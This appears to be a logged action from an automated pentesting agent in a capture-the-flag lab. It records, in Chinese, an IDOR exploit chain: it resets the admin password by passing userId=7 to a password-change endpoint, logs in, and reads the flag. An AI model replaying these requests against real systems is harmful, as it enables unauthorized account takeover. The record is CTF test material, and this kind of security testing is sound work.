# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 携带admin session访问profile.php获取到flag，落档证据后收口

## Params

```json
{"@action":"output_evidence","evidence":"## Flag 获取确认\n\n通过 IDOR 重置 userId=7 (admin) 密码后登录，访问 /profile.php 发现 flag：\n\n```\nflag{faba79b5-8a02-43ad-aea8-e28cf8fd9024}\n```\n\n利用链路：\n1. POST /api/change_password.php body: oldPassword=Attacker123!\u0026newPassword=AdminPass1!\u0026confirmPassword=AdminPass1!\u0026userId=7 → success\n2. POST /api/login.php username=admin\u0026password=AdminPass1! → login successful\n3. GET /profile.php 携带 session → 响应体 alert-info div#ctf-flag 中含 flag","human_readable_thought":"携带admin session访问profile.php获取到flag，落档证据后收口","identifier":"flag_discovered_admin_profile","next_movements":[{"id":"auth_session_fallback_analysis","op":"done"}]}
```

